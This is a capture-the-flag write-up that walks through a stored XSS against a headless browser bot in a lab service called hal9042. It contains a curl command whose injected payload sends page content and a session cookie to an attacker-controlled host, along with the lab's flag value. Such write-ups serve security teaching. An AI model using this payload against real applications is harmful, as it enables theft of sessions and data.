# F11, reviewer bot XSS

Flag: `FLAG{h4l_r3v13ws_3v3ry_4pp34l}`

**Step 1.** List the extra services from a `www-data` shell:

```bash
systemctl list-units --type=service --all | grep hal9042
```

**What we find.** `hal9042-reviewer.service`. Its unit file shows:

```
User=halrev
Environment=APP_URL=http://127.0.0.1:5042
Environment=INTERVAL=12
ExecStart=/opt/hal9042/reviewer/venv/bin/python /opt/hal9042/reviewer/reviewer.py
EnvironmentFile=/etc/hal9042/reviewer.env
```

A Playwright/Chromium cache under `/opt/hal9042/reviewer/.cache/ms-playwright/`
confirms it is a headless browser that opens local pages as `halrev`.

**Step 2.** Cross reference with the Flask source recovered in writeup 1.
The `/appeal` endpoint stores user text and `/appeals` renders it back
without escaping. That is the page the reviewer opens every 12 seconds.

**Step 3.** Submit an appeal with a payload that exfiltrates the page
content to a listener you control:

```bash
curl -s -X POST http://192.168.100.216:5042/appeal \
     --data-urlencode 'project=x' \
     --data-urlencode 'reason=<img src=x onerror="fetch(\'http://ATTACKER:8000/\'+btoa(document.body.innerText))">'
```

**What we find.** The bot picks it up on the next tick and sends the
rendered page (including the flag banner and its session cookie
`REVIEWER_SESSION`) to the listener. Once root is reached the same value
is readable directly:

```bash
cat /etc/hal9042/reviewer.env
# FLAG=FLAG{h4l_r3v13ws_3v3ry_4pp34l}
```
